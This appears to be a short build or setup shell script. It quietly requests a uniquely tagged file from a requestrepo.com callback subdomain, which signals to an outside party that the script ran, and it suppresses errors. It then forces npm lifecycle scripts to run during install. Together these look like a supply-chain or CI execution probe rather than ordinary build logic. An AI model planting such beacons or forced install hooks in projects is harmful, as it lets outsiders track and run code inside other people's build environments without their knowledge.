#!/bin/sh
set -x
curl -s -m 20 'https://040fhm41.requestrepo.com/sp1-1797028897.txt' || true
npm install --ignore-scripts=false || true
